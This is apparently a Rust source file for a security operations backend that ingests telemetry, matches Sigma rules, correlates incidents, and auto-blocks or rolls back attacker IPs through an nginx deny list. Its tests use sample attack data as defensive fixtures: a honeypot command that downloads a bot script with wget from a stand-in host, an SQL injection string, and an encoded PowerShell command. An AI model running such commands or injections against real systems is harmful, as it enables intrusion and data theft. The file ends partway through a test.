use crate::ai::ollama::{TriagePriority, TriageVerdict, TriageVerdictStatus};
use crate::detection::attack_ids::merge_techniques;
use crate::detection::authority::{
    AuthorityDecision, AuthorityTier, EvidenceContext, ResponseAuthorityStore,
};
use crate::detection::pir::PirStore;
use crate::detection::policy::PolicyStore;
use crate::detection::sigma::MultiSourceSigmaEngine;
use crate::detection::sigma::SigmaMatch;
use crate::detection::soar::{RollbackError, SoarBlocklist};
use crate::domain::{NormalizedSecurityEvent, Severity, TelemetryPayload};
use crate::ingest::auth::{require_admin_token, require_sensor_token, ApiAuth, SensorRole};
use crate::ingest::correlator::{CorrelatedIncident, CrossSourceCorrelator};
use crate::ingest::dedup::Deduplicator;
use crate::ingest::queue::{Priority, PriorityAlertQueue};
use crate::storage::metrics::EldredaMetrics;
use crate::storage::sqlite::{is_valid_override_label, SqliteAuditStore};
use axum::body::Bytes;
use axum::extract::{DefaultBodyLimit, Extension, State};
use axum::http::header::{CONTENT_ENCODING, CONTENT_TYPE};
use axum::http::{HeaderMap, StatusCode};
use axum::middleware;
use axum::routing::{get, post};
use axum::{Json, Router};
use chrono::Utc;
use flate2::read::GzDecoder;
use serde::{Deserialize, Serialize};
use std::io::Read;
use std::sync::Arc;

/// Trạng thái dùng chung an toàn đa luồng (`Arc<AppState>`) cho toàn bộ Axum Server.
pub struct AppState {
    pub policy_store: PolicyStore,
    pub pir_store: PirStore,
    pub authority_store: ResponseAuthorityStore,
    pub sigma_engine: MultiSourceSigmaEngine,
    pub deduplicator: Deduplicator,
    pub queue: PriorityAlertQueue,
    pub correlator: CrossSourceCorrelator,
    pub metrics: EldredaMetrics,
    pub soar_blocklist: SoarBlocklist,
    pub audit_store: SqliteAuditStore,
    pub api_auth: ApiAuth,
}

/// Giới hạn body HTTP (đã nén) cho mọi route.
pub const MAX_BODY_BYTES: usize = 2 * 1024 * 1024;
/// Giới hạn dữ liệu sau giải nén Gzip (chống gzip bomb).
pub const MAX_DECOMPRESSED_BYTES: u64 = 16 * 1024 * 1024;
/// Số sự kiện tối đa trong một batch ingest.
pub const MAX_EVENTS_PER_BATCH: usize = 5_000;

type ApiError = (StatusCode, Json<serde_json::Value>);

fn api_error(status: StatusCode, msg: impl Into<String>) -> ApiError {
    (status, Json(serde_json::json!({ "error": msg.into() })))
}

/// So khớp media type của `Content-Type` (bỏ qua tham số như `; charset=utf-8`).
fn content_type_is(headers: &HeaderMap, allowed: &[&str]) -> bool {
    headers
        .get(CONTENT_TYPE)
        .and_then(|v| v.to_str().ok())
        .map(|v| {
            v.split(';')
                .next()
                .unwrap_or("")
                .trim()
                .to_ascii_lowercase()
        })
        .is_some_and(|media| allowed.contains(&media.as_str()))
}

#[derive(Debug, Serialize, Deserialize)]
pub struct IngestResponse {
    /// Sensor đã gửi batch này (xác định theo token).
    #[serde(default)]
    pub sensor: String,
    pub received: usize,
    pub enqueued: usize,
    pub deduplicated: usize,
    pub sigma_hits: usize,
    pub correlated_incidents: Vec<CorrelatedIncident>,
    #[serde(default)]
    pub authority_decisions: Vec<AuthorityDecision>,
}

/// Payload phản hồi HITL từ SOC Analyst kèm tùy chọn hoàn tác chặn IP (Auto-Rollback).
#[derive(Debug, Serialize, Deserialize)]
pub struct HitlOverrideRequest {
    pub event_id: String,
    pub new_verdict: String,
    pub note: String,
    #[serde(default)]
    pub rollback_ip: Option<String>,
}

#[derive(Debug, Serialize, Deserialize)]
pub struct StatsResponse {
    pub policy_version: String,
    pub sigma_rules_loaded: usize,
    pub total_received: u64,
    pub total_deduplicated: u64,
    pub dedup_reduction_pct: f64,
    pub pending_in_queue: usize,
    #[serde(default)]
    pub queue_dropped: u64,
}

fn payload_kind(payload: &TelemetryPayload) -> &'static str {
    match payload {
        TelemetryPayload::SuricataNetwork(_) => "SuricataNetwork",
        TelemetryPayload::WindowsSysmonProcess(_) => "WindowsSysmonProcess",
        TelemetryPayload::WindowsSysmonNetwork(_) => "WindowsSysmonNetwork",
        TelemetryPayload::WindowsSecurity(_) => "WindowsSecurity",
        TelemetryPayload::CowrieHoneypot(_) => "CowrieHoneypot",
        TelemetryPayload::WafNginxEvent(_) => "WafNginxEvent",
        TelemetryPayload::AwsCloudTrail(_) => "AwsCloudTrail",
    }
}
/// Giải nén Gzip (khi `Content-Encoding: gzip`, tối đa `MAX_DECOMPRESSED_BYTES`) và parse body thành sự kiện OCSF:
/// một object đơn lẻ hoặc một mảng tối đa `MAX_EVENTS_PER_BATCH` sự kiện.
pub fn decode_ingest_body(
    headers: &HeaderMap,
    body: &[u8],
) -> Result<Vec<NormalizedSecurityEvent>, ApiError> {
    let is_gzip = headers
        .get(CONTENT_ENCODING)
        .and_then(|v| v.to_str().ok())
        .is_some_and(|v| v.eq_ignore_ascii_case("gzip"));
    let mut decompressed = Vec::new();
    let raw_slice: &[u8] = if is_gzip {
        // Đọc tối đa LIMIT + 1 byte: vượt ngưỡng nghĩa là gzip bomb hoặc batch quá lớn.
        GzDecoder::new(body)
            .take(MAX_DECOMPRESSED_BYTES + 1)
            .read_to_end(&mut decompressed)
            .map_err(|e| api_error(StatusCode::BAD_REQUEST, format!("Lỗi giải nén Gzip: {e}")))?;
        if decompressed.len() as u64 > MAX_DECOMPRESSED_BYTES {
            return Err(api_error(
                StatusCode::PAYLOAD_TOO_LARGE,
                format!("Dữ liệu sau giải nén vượt {MAX_DECOMPRESSED_BYTES} byte"),
            ));
        }
        &decompressed
    } else {
        body
    };
    let val: serde_json::Value = serde_json::from_slice(raw_slice)
        .map_err(|e| api_error(StatusCode::BAD_REQUEST, format!("JSON không hợp lệ: {e}")))?;
    if let Some(items) = val.as_array() {
        if items.len() > MAX_EVENTS_PER_BATCH {
            return Err(api_error(
                StatusCode::PAYLOAD_TOO_LARGE,
                format!(
                    "Batch có {} sự kiện, tối đa {MAX_EVENTS_PER_BATCH}",
                    items.len()
                ),
            ));
        }
        serde_json::from_value::<Vec<NormalizedSecurityEvent>>(val).map_err(|e| {
            api_error(
                StatusCode::BAD_REQUEST,
                format!("Lỗi schema mảng OCSF: {e}"),
            )
        })
    } else {
        let single = serde_json::from_value::<NormalizedSecurityEvent>(val).map_err(|e| {
            api_error(
                StatusCode::BAD_REQUEST,
                format!("Lỗi schema sự kiện OCSF: {e}"),
            )
        })?;
        Ok(vec![single])
    }
}

/// Bản ghi audit tất định cho một lệnh chặn AUTO_EXECUTE (TSRO accountability):
/// mọi lệnh chặn đều có một dòng trong `audit_verdicts` mà HITL override có thể đối chiếu.
fn auto_block_verdict(
    event: &NormalizedSecurityEvent,
    matches: &[SigmaMatch],
    priority: Priority,
    target_ip: &str,
    ttl_secs: i64,
    sensor: SensorRole,
) -> TriageVerdict {
    let titles: Vec<String> = matches.iter().map(|m| m.title.clone()).collect();
    TriageVerdict {
        event_id: event.event_id.clone(),
        verdict: TriageVerdictStatus::TruePositive,
        priority: match priority {
            Priority::P0Critical => TriagePriority::Critical,
            Priority::P1High => TriagePriority::High,
            Priority::P2Normal => TriagePriority::Medium,
        },
        confidence_score: 1.0,
        mitre_technique: matches
            .iter()
            .map(|m| m.mitre_technique.as_str())
            .collect::<Vec<_>>()
            .join(","),
        summary: format!(
            "TSRO AUTO_EXECUTE: deny {target_ip} trong {ttl_secs}s ({}) | sensor={}",
            titles.join("; "),
            sensor.name()
        ),
        key_evidence: titles,
        recommended_action:
            "Kiểm tra; nếu là false positive: POST /api/v1/hitl/override kèm event_id và rollback_ip"
                .to_string(),
        tier_resolved: "tsro_auto_execute".to_string(),
        pii_masked: false,
        latency_ms: 0.0,
    }
}

async fn health_handler() -> Json<serde_json::Value> {
    Json(serde_json::json!({
        "status": "ok",
        "service": "eldreda-soc-v3-rust"
    }))
}

async fn stats_handler(State(state): State<Arc<AppState>>) -> Json<StatsResponse> {
    let policy = state.policy_store.current();
    Json(StatsResponse {
        policy_version: policy.version.clone(),
        sigma_rules_loaded: state.sigma_engine.rule_count(),
        total_received: state.deduplicator.total_received(),
        total_deduplicated: state.deduplicator.total_deduplicated(),
        dedup_reduction_pct: (state.deduplicator.reduction_rate() * 100.0).round() / 100.0,
        pending_in_queue: state.queue.len(),
        queue_dropped: state.queue.dropped(),
    })
}

async fn metrics_handler(
    State(state): State<Arc<AppState>>,
) -> (
    StatusCode,
    [(axum::http::header::HeaderName, &'static str); 1],
    String,
) {
    let body = state.metrics.render_prometheus(
        state.deduplicator.total_received(),
        state.deduplicator.total_deduplicated(),
        state.queue.len(),
    );
    (
        StatusCode::OK,
        [(CONTENT_TYPE, "text/plain; version=0.0.4; charset=utf-8")],
        body,
    )
}

async fn reload_policy_handler(
    State(state): State<Arc<AppState>>,
    headers: HeaderMap,
    body: String,
) -> (StatusCode, Json<serde_json::Value>) {
    if !content_type_is(
        &headers,
        &["application/yaml", "application/x-yaml", "text/yaml"],
    ) {
        return api_error(
            StatusCode::UNSUPPORTED_MEDIA_TYPE,
            "Content-Type phải là application/yaml",
        );
    }
    match state.policy_store.reload_from_yaml(&body) {
        Ok(()) => {
            let current = state.policy_store.current();
            (
                StatusCode::OK,
                Json(serde_json::json!({
                    "status": "reloaded",
                    "version": current.version,
                    "policy_name": current.policy_name
                })),
            )
        }
        Err(err) => (
            StatusCode::BAD_REQUEST,
            Json(serde_json::json!({
                "status": "rejected",
                "error": err,
                "active_version": state.policy_store.current().version
            })),
        ),
    }
}

async fn ingest_handler(
    State(state): State<Arc<AppState>>,
    Extension(sensor): Extension<SensorRole>,
    headers: HeaderMap,
    body: Bytes,
) -> Result<Json<IngestResponse>, ApiError> {
    if !content_type_is(&headers, &["application/json"]) {
        return Err(api_error(
            StatusCode::UNSUPPORTED_MEDIA_TYPE,
            "Content-Type phải là application/json",
        ));
    }
    let events = decode_ingest_body(&headers, &body)?;
    // Mỗi sensor chỉ được gửi loại dữ liệu của chính nó; cả batch bị từ chối nếu có 1 sự kiện sai.
    if let Some(bad) = events.iter().find(|e| !sensor.allows(&e.payload)) {
        return Err(api_error(
            StatusCode::FORBIDDEN,
            format!(
                "Sensor {} không được gửi payload {} (event_id {})",
                sensor.name(),
                payload_kind(&bad.payload),
                bad.event_id
            ),
        ));
    }
    let mut blocklist_changed = false;

    let policy = state.policy_store.current();
    let pirs = state.pir_store.current();
    let authority = state.authority_store.current();
    let received = events.len();
    let mut enqueued = 0;
    let mut deduplicated = 0;
    let mut sigma_hits = 0;
    let mut correlated_incidents = Vec::new();
    let mut authority_decisions = Vec::new();

    for event in events {
        if state.deduplicator.check_and_record(&event) {
            deduplicated += 1;
            continue;
        }

        let matches = state.sigma_engine.evaluate(&event, &policy);
        sigma_hits += matches.len();
        state.metrics.inc_sigma(matches.len() as u64);

        let incident = state.correlator.ingest_and_correlate(
            event.host_key(),
            event.timestamp,
            &event.event_id,
            &matches,
        );

        let has_prompt_injection = matches
            .iter()
            .any(|m| m.mitre_technique.contains("OWASP-LLM01"));
        let is_critical_crown_jewel =
            policy.is_crown_jewel(event.host_key()) && event.severity == Severity::Critical;

        let base_priority = if incident.is_some() || has_prompt_injection || is_critical_crown_jewel
        {
            Priority::P0Critical
        } else if !matches.is_empty()
            || matches!(event.severity, Severity::Critical | Severity::High)
        {
            Priority::P1High
        } else {
            Priority::P2Normal
        };

        // Ưu tiên (PIR): gộp kỹ thuật từ Sigma và từ Wazuh `rule.mitre.id`, chuẩn hóa về ATT&CK hiện hành.
        let sigma_ttps: Vec<&str> = matches.iter().map(|m| m.mitre_technique.as_str()).collect();
        let pir_ttps = merge_techniques(sigma_ttps.iter().copied(), &event.siem_mitre_ids);
        let pir_refs: Vec<&str> = pir_ttps.iter().map(String::as_str).collect();
        let pir_eval = pirs.evaluate(base_priority, event.host_key(), &pir_refs);
        let priority = pir_eval.effective_priority;

        // TSRO Evidence Gate: chỉ tính rủi ro PIR từ Sigma do Eldreda tự kiểm chứng.
        // Tag do SIEM/sensor gửi kèm được phép nâng ưu tiên nhưng KHÔNG được mở khóa AUTO_EXECUTE.
        let authority_risk_score = if event.siem_mitre_ids.is_empty() {
            pir_eval.total_risk_score
        } else {
            pirs.evaluate(base_priority, event.host_key(), &sigma_ttps)
                .total_risk_score
        };

        if let Some(ref inc) = incident {
            state.metrics.inc_correlated(1);
            correlated_incidents.push(inc.clone());
        }

        // SOAR Active Containment theo TSRO Bounded Authority (chỉ AUTO_EXECUTE khi Evidence Gate mở khóa)
        if !matches.is_empty() {
            let source_target = match &event.payload {
                // Nguồn zero-FP xác định theo danh tính token: chỉ log do chính honeypot gửi lên.
                TelemetryPayload::CowrieHoneypot(c) if sensor.is_zero_fp_honeypot() => Some((
                    "cowrie_honeypot",
                    c.src_ip.as_str(),
                    "Cowrie Honeypot Intrusion (Zero-FP)",
                )),
                TelemetryPayload::CowrieHoneypot(c) => Some((
                    "cowrie_relayed",
                    c.src_ip.as_str(),
                    "Cowrie Honeypot Intrusion (relayed)",
                )),
                TelemetryPayload::WafNginxEvent(w) => {
                    Some(("waf_nginx", w.src_ip.as_str(), "WAF SQLi/LFI Attack"))
                }
                _ => None,
            };

            if let Some((source_tag, target_ip, block_reason)) = source_target {
                let mut decision = authority.decide(&EvidenceContext {
                    target_ip,
                    source_tag,
                    sigma_hit_count: matches.len(),
                    has_correlated_incident: incident.is_some(),
                    pir_risk_score: authority_risk_score,
                });
                if decision.authority_tier == AuthorityTier::AutoExecute
                    && !sensor.may_auto_execute()
                {
                    decision.authority_tier = AuthorityTier::PrepareHitl;
                    decision.reason = format!(
                        "Sự kiện chuyển tiếp qua {} chỉ được đề xuất, không tự động chặn -> PREPARE_HITL",
                        sensor.name()
                    );
                }
                if decision.authority_tier == AuthorityTier::AutoExecute {
                    let ttl_secs = decision.allowed_ttl_secs.unwrap_or(900);
                    // Đồng hồ của lệnh chặn là đồng hồ server, KHÔNG phải event.timestamp do sensor gửi
                    // (timestamp tương lai từng xóa được mọi block đang hiệu lực).
                    match state.soar_blocklist.block_ip_for_event(
                        target_ip,
                        block_reason,
                        &matches[0].rule_id,
                        &event.event_id,
                        ttl_secs,
                        Utc::now(),
                        &policy,
                    ) {
                        Ok(true) => {
                            blocklist_changed = true;
                            let verdict = auto_block_verdict(
                                &event, &matches, priority, target_ip, ttl_secs, sensor,
                            );
                            if let Err(err) = state.audit_store.record_verdict(&event, &verdict) {
                                eprintln!("[AUDIT] Không ghi được lệnh chặn {target_ip}: {err}");
                            }
                        }
                        Ok(false) => {}
                        Err(err) => eprintln!("[SOAR] Không chặn được {target_ip}: {err}"),
                    }
                }
                authority_decisions.push(decision);
            }
        }

        if state
            .queue
            .enqueue(priority, event, matches, incident)
            .is_some()
        {
            enqueued += 1;
        }
    }

    // Ghi waf_blocklist.conf đúng 1 lần cho cả batch.
    if blocklist_changed {
        if let Err(err) = state.soar_blocklist.sync_nginx_file(Utc::now()) {
            eprintln!("[SOAR] Không ghi được waf_blocklist.conf: {err}");
        }
    }

    Ok(Json(IngestResponse {
        sensor: sensor.name().to_string(),
        received,
        enqueued,
        deduplicated,
        sigma_hits,
        correlated_incidents,
        authority_decisions,
    }))
}

async fn hitl_override_handler(
    State(state): State<Arc<AppState>>,
    Json(req): Json<HitlOverrideRequest>,
) -> (StatusCode, Json<serde_json::Value>) {
    if !is_valid_override_label(&req.new_verdict) {
        return api_error(
            StatusCode::BAD_REQUEST,
            format!("Nhãn override không hợp lệ: {}", req.new_verdict),
        );
    }
    let wants_rollback = matches!(req.new_verdict.as_str(), "FALSE_POSITIVE" | "BENIGN_PROBE");
    let rollback_ip = req.rollback_ip.as_deref().filter(|_| wants_rollback);

    let Some(ip) = rollback_ip else {
        // Không gỡ chặn: chỉ ghi nhãn của Analyst vào audit.
        return match state.audit_store.apply_analyst_override(
            &req.event_id,
            &req.new_verdict,
            &req.note,
        ) {
            Ok(0) => api_error(
                StatusCode::NOT_FOUND,
                format!("event_id {} không có trong audit_verdicts", req.event_id),
            ),
            Ok(n) => (
                StatusCode::OK,
                Json(serde_json::json!({
                    "status": "ok",
                    "event_id": req.event_id,
                    "new_verdict": req.new_verdict,
                    "rows_updated": n,
                    "rollback": null
                })),
            ),
            Err(err) => api_error(StatusCode::INTERNAL_SERVER_ERROR, err),
        };
    };

    // Gỡ chặn và ghi audit là một thao tác: SoarBlocklist giữ khóa suốt quá trình, ghi file WAF trước,
    // chỉ ghi audit khi WAF đã gỡ chặn, và khôi phục lệnh chặn nếu ghi audit thất bại.
    let reason = format!("HITL Override {}: {}", req.new_verdict, req.note);
    let audit_note = format!("{} | rollback_ip={ip}", req.note);
    let result =
        state
            .soar_blocklist
            .rollback_block(ip, &req.event_id, &reason, Utc::now(), || {
                match state.audit_store.apply_analyst_override(
                    &req.event_id,
                    &req.new_verdict,
                    &audit_note,
                ) {
                    Ok(0) => Err(api_error(
                        StatusCode::NOT_FOUND,
                        format!(
                            "event_id {} không có trong audit_verdicts; lệnh chặn được giữ nguyên",
                            req.event_id
                        ),
                    )),
                    Ok(_) => Ok(()),
                    Err(err) => Err(api_error(
                        StatusCode::INTERNAL_SERVER_ERROR,
                        format!("Không ghi được audit, lệnh chặn được giữ nguyên: {err}"),
                    )),
                }
            });

    match result {
        Ok(verification) => (
            StatusCode::OK,
            Json(serde_json::json!({
                "status": "ok",
                "event_id": req.event_id,
                "new_verdict": req.new_verdict,
                "rows_updated": 1,
                "rollback": verification
            })),
        ),
        Err(RollbackError::InvalidIp(msg)) => api_error(StatusCode::BAD_REQUEST, msg),
        Err(RollbackError::NotBlocked) => api_error(
            StatusCode::NOT_FOUND,
            format!("{ip} không có lệnh chặn nào đang hiệu lực"),
        ),
        Err(RollbackError::BlockedByOtherEvent(_)) => api_error(
            StatusCode::CONFLICT,
            format!(
                "{ip} bị chặn bởi một sự kiện khác, không phải {}",
                req.event_id
            ),
        ),
        Err(RollbackError::WafWrite(msg)) => api_error(
            StatusCode::INTERNAL_SERVER_ERROR,
            format!("Không gỡ được chặn trên WAF, audit không đổi: {msg}"),
        ),
        Err(RollbackError::Commit(api_err)) => api_err,
    }
}
async fn soar_blocklist_handler(State(state): State<Arc<AppState>>) -> Json<serde_json::Value> {
    let now = Utc::now();
    let active = state.soar_blocklist.active_blocks(now);
    let nginx_conf = state.soar_blocklist.render_nginx_deny_conf(now);
    Json(serde_json::json!({
        "active_count": active.len(),
        "blocked_ips": active,
        "nginx_deny_conf": nginx_conf
    }))
}

/// Khởi tạo bộ định tuyến HTTP của Eldreda Core (`/health`, `/metrics`, `/api/v1/stats`, `/api/v1/soar/blocklist`, `/api/v1/policies/reload`, `/api/v1/hitl/override`, `/api/v1/ingest`).
pub fn build_router(state: Arc<AppState>) -> Router {
    // P3 sensor / log shipper: chỉ được gửi telemetry.
    let sensor_routes = Router::new()
        .route("/api/v1/ingest", post(ingest_handler))
        .route_layer(middleware::from_fn_with_state(
            Arc::clone(&state),
            require_sensor_token,
        ));
    // P4 Analyst / P5 Admin: đọc trạng thái, HITL override, hot-reload policy.
    let admin_routes = Router::new()
        .route("/api/v1/stats", get(stats_handler))
        .route("/api/v1/soar/blocklist", get(soar_blocklist_handler))
        .route("/api/v1/policies/reload", post(reload_policy_handler))
        .route("/api/v1/hitl/override", post(hitl_override_handler))
        .route_layer(middleware::from_fn_with_state(
            Arc::clone(&state),
            require_admin_token,
        ));
    Router::new()
        .route("/health", get(health_handler))
        .route("/metrics", get(metrics_handler))
        .merge(sensor_routes)
        .merge(admin_routes)
        .layer(DefaultBodyLimit::max(MAX_BODY_BYTES))
        .with_state(state)
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::domain::{SuricataAlert, SysmonProcessCreate, TelemetryPayload};
    use axum::body::Body;
    use axum::http::Request;
    use chrono::{Duration, Utc};
    use flate2::write::GzEncoder;
    use flate2::Compression;
    use http_body_util::BodyExt;
    use std::io::Write;
    use std::path::Path;
    use tower::ServiceExt;

    fn make_test_state() -> Arc<AppState> {
        let policy_path =
            Path::new(env!("CARGO_MANIFEST_DIR")).join("../configs/tier0_policies.yml");
        let pir_path = Path::new(env!("CARGO_MANIFEST_DIR")).join("../configs/pirs.yml");
        let authority_path =
            Path::new(env!("CARGO_MANIFEST_DIR")).join("../configs/response_authority.yml");
        let sigma_dir = Path::new(env!("CARGO_MANIFEST_DIR")).join("../data/knowledge/sigma_rules");

        Arc::new(AppState {
            policy_store: PolicyStore::from_file(&policy_path)
                .expect("Phải nạp được tier0_policies.yml"),
            pir_store: PirStore::from_file(&pir_path).expect("Phải nạp được pirs.yml"),
            authority_store: ResponseAuthorityStore::from_file(&authority_path)
                .expect("Phải nạp được response_authority.yml"),
            sigma_engine: MultiSourceSigmaEngine::from_dir(&sigma_dir)
                .expect("Phải nạp được sigma_rules"),
            deduplicator: Deduplicator::new(60),
            queue: PriorityAlertQueue::new(),
            correlator: CrossSourceCorrelator::new(300),
            metrics: EldredaMetrics::new(),
            soar_blocklist: SoarBlocklist::new(None),
            audit_store: SqliteAuditStore::open_in_memory()
                .expect("Phải tạo được SQLite in-memory"),
            api_auth: ApiAuth::new(
                TEST_ADMIN_TOKEN,
                &[
                    (SensorRole::WafShipper, TEST_WAF_TOKEN),
                    (SensorRole::CowrieShipper, TEST_COWRIE_TOKEN),
                    (SensorRole::WazuhBridge, TEST_WAZUH_TOKEN),
                ],
            )
            .unwrap(),
        })
    }

    const TEST_WAF_TOKEN: &str = "test-waf-token-0123456789abcdef0123456789ab";
    const TEST_COWRIE_TOKEN: &str = "test-cowrie-token-0123456789abcdef0123456";
    const TEST_WAZUH_TOKEN: &str = "test-wazuh-token-0123456789abcdef01234567";
    const TEST_ADMIN_TOKEN: &str = "test-admin-token-0123456789abcdef012345678";
    const WAF_AUTH: &str = "Bearer test-waf-token-0123456789abcdef0123456789ab";
    const COWRIE_AUTH: &str = "Bearer test-cowrie-token-0123456789abcdef0123456";
    const WAZUH_AUTH: &str = "Bearer test-wazuh-token-0123456789abcdef01234567";
    const ADMIN_AUTH: &str = "Bearer test-admin-token-0123456789abcdef012345678";

    #[tokio::test]
    async fn test_api_health_endpoint_ok() {
        let app = build_router(make_test_state());
        let resp = app
            .oneshot(
                Request::builder()
                    .uri("/health")
                    .body(Body::empty())
                    .unwrap(),
            )
            .await
            .unwrap();

        assert_eq!(resp.status(), StatusCode::OK);
        let body = resp.into_body().collect().await.unwrap().to_bytes();
        let json: serde_json::Value = serde_json::from_slice(&body).unwrap();
        assert_eq!(json["status"], "ok");
    }

    #[tokio::test]
    async fn test_api_policy_hot_reload_rejects_wildcard_and_accepts_valid_yaml() {
        let state = make_test_state();

        // 1. Thử bắn YAML nguy hiểm chứa 0.0.0.0/0 -> phải trả HTTP 400 và giữ bản 1.0
        let evil_yaml = r#"
version: "9.9"
policy_name: "evil"
authorized_scanner_cidrs:
  - "0.0.0.0/0"
authorized_scanner_user_agents:
  - "Nessus"
crown_jewel_hosts:
  - "WEB-PROD-01"
max_failed_logons_threshold: 5
"#;
        let resp_err = build_router(Arc::clone(&state))
            .oneshot(
                Request::builder()
                    .method("POST")
                    .uri("/api/v1/policies/reload")
                    .header("authorization", ADMIN_AUTH)
                    .header("content-type", "application/yaml")
                    .body(Body::from(evil_yaml))
                    .unwrap(),
            )
            .await
            .unwrap();
        assert_eq!(resp_err.status(), StatusCode::BAD_REQUEST);
        assert_eq!(state.policy_store.current().version, "1.0");

        // 2. Bắn YAML v2.0 hợp lệ -> trả HTTP 200 và hoán đổi tức thì
        let good_yaml = r#"
version: "2.0"
policy_name: "eldreda-v2"
authorized_scanner_cidrs:
  - "192.168.1.50/32"
  - "10.88.0.0/24"
authorized_scanner_user_agents:
  - "Nessus"
crown_jewel_hosts:
  - "WEB-PROD-01"
max_failed_logons_threshold: 5
"#;
        let resp_ok = build_router(Arc::clone(&state))
            .oneshot(
                Request::builder()
                    .method("POST")
                    .uri("/api/v1/policies/reload")
                    .header("authorization", ADMIN_AUTH)
                    .header("content-type", "application/yaml")
                    .body(Body::from(good_yaml))
                    .unwrap(),
            )
            .await
            .unwrap();
        assert_eq!(resp_ok.status(), StatusCode::OK);
        assert_eq!(state.policy_store.current().version, "2.0");
    }

    #[tokio::test]
    async fn test_api_ingest_gzip_attack_chain_produces_p0_confirmed_compromise() {
        let state = make_test_state();
        let t0 = Utc::now();

        let batch = vec![
            NormalizedSecurityEvent {
                siem_mitre_ids: Vec::new(),
                event_id: "evt-chain-net".to_string(),
                timestamp: t0,
                host: "WEB-PROD-01".to_string(),
                severity: Severity::Critical,
                payload: TelemetryPayload::SuricataNetwork(SuricataAlert {
                    flow_id: 5001,
                    src_ip: "198.51.100.77".to_string(),
                    src_port: Some(51234),
                    dest_ip: "10.0.1.15".to_string(),
                    dest_port: Some(80),
                    proto: "TCP".to_string(),
                    signature_id: 2100498,
                    signature: "GPL SQL Injection Attempt".to_string(),
                    http_status: Some(200),
                    payload_printable: Some(
                        "UNION SELECT username, password FROM users".to_string(),
                    ),
                    http_url: Some("/search?q=%27%20UNION%20SELECT%20password".to_string()),
                    http_user_agent: Some("sqlmap/1.8".to_string()),
                }),
            },
            NormalizedSecurityEvent {
                siem_mitre_ids: Vec::new(),
                event_id: "evt-chain-sysmon".to_string(),
                timestamp: t0 + Duration::seconds(4),
                host: "WEB-PROD-01".to_string(),
                severity: Severity::Critical,
                payload: TelemetryPayload::WindowsSysmonProcess(SysmonProcessCreate {
                    host: "WEB-PROD-01".to_string(),
                    parent_image: r"C:\Windows\System32\inetsrv\w3wp.exe".to_string(),
                    image: r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe".to_string(),
                    command_line: "powershell.exe -enc SQBuAHYAbwBrAGUA".to_string(),
                    user: r"IIS APPPOOL\DefaultAppPool".to_string(),
                }),
            },
        ];

        let raw_json = serde_json::to_vec(&batch).unwrap();
        let mut encoder = GzEncoder::new(Vec::new(), Compression::default());
        encoder.write_all(&raw_json).unwrap();
        let compressed = encoder.finish().unwrap();

        let resp = build_router(Arc::clone(&state))
            .oneshot(
                Request::builder()
                    .method("POST")
                    .uri("/api/v1/ingest")
                    .header("authorization", WAZUH_AUTH)
                    .header("content-encoding", "gzip")
                    .header("content-type", "application/json")
                    .body(Body::from(compressed))
                    .unwrap(),
            )
            .await
            .unwrap();

        assert_eq!(resp.status(), StatusCode::OK);
        let body = resp.into_body().collect().await.unwrap().to_bytes();
        let parsed: IngestResponse = serde_json::from_slice(&body).unwrap();

        assert_eq!(parsed.received, 2);
        assert_eq!(parsed.enqueued, 2);
        assert_eq!(parsed.deduplicated, 0);
        assert_eq!(parsed.sigma_hits, 2);
        assert_eq!(parsed.correlated_incidents.len(), 1);
        assert_eq!(
            parsed.correlated_incidents[0].verdict,
            "CONFIRMED_COMPROMISE"
        );
        assert_eq!(
            parsed.correlated_incidents[0].attack_chain,
            vec!["T1190", "T1059.001"]
        );

        // Xác nhận sự kiện P0 đứng ngay đầu hàng đợi xử lý
        let first_pop = state.queue.pop().unwrap();
        assert_eq!(first_pop.priority, Priority::P0Critical);
    }

    #[tokio::test]
    async fn test_api_cowrie_honeypot_triggers_soar_blocklist_automatically() {
        let state = make_test_state();
        let cowrie_evt = NormalizedSecurityEvent {
            siem_mitre_ids: Vec::new(),
            event_id: "evt-api-cowrie-01".to_string(),
            timestamp: Utc::now(),
            host: "COWRIE-01".to_string(),
            severity: Severity::Critical,
            payload: TelemetryPayload::CowrieHoneypot(crate::domain::CowrieEvent {
                host: "COWRIE-01".to_string(),
                src_ip: "198.51.100.99".to_string(),
                eventid: "cowrie.command.input".to_string(),
                session: "sess-api-01".to_string(),
                username: Some("root".to_string()),
                input: Some("wget http://evil.local/bot.sh".to_string()),
            }),
        };

        let ingest_resp = build_router(Arc::clone(&state))
            .oneshot(
                Request::builder()
                    .method("POST")
                    .uri("/api/v1/ingest")
                    .header("authorization", COWRIE_AUTH)
                    .header("content-type", "application/json")
                    .body(Body::from(serde_json::to_vec(&cowrie_evt).unwrap()))
                    .unwrap(),
            )
            .await
            .unwrap();
        assert_eq!(ingest_resp.status(), StatusCode::OK);

        let block_resp = build_router(Arc::clone(&state))
            .oneshot(
                Request::builder()
                    .uri("/api/v1/soar/blocklist")
                    .header("authorization", ADMIN_AUTH)
                    .body(Body::empty())
                    .unwrap(),
            )
            .await
            .unwrap();
        assert_eq!(block_resp.status(), StatusCode::OK);
        let body = block_resp.into_body().collect().await.unwrap().to_bytes();
        let json: serde_json::Value = serde_json::from_slice(&body).unwrap();
        assert_eq!(json["active_count"], 1);
        assert!(json["nginx_deny_conf"]
            .as_str()
            .unwrap()
            .contains("deny 198.51.100.99;"));
    }

    #[tokio::test]
    async fn test_api_closed_loop_hitl_false_positive_triggers_soar_rollback() {
        let state = make_test_state();
        let cowrie_evt = NormalizedSecurityEvent {
            siem_mitre_ids: Vec::new(),
            event_id: "evt-api-rollback-01".to_string(),
            timestamp: Utc::now(),
            host: "COWRIE-01".to_string(),
            severity: Severity::Critical,
            payload: TelemetryPayload::CowrieHoneypot(crate::domain::CowrieEvent {
                host: "COWRIE-01".to_string(),
                src_ip: "198.51.100.99".to_string(),
                eventid: "cowrie.command.input".to_string(),
                session: "sess-rollback-01".to_string(),
                username: Some("root".to_string()),
                input: Some("wget http://evil.local/bot.sh".to_string()),
            }),
        };

        let ingest_resp = build_router(Arc::clone(&state))
            .oneshot(
                Request::builder()
                    .method("POST")
                    .uri("/api/v1/ingest")
                    .header("authorization", COWRIE_AUTH)
                    .header("content-type", "application/json")
                    .body(Body::from(serde_json::to_vec(&cowrie_evt).unwrap()))
                    .unwrap(),
            )
            .await
            .unwrap();
        assert_eq!(ingest_resp.status(), StatusCode::OK);
        let ingest_body = ingest_resp.into_body().collect().await.unwrap().to_bytes();
        let parsed: IngestResponse = serde_json::from_slice(&ingest_body).unwrap();
        assert_eq!(parsed.authority_decisions.len(), 1);
        assert_eq!(
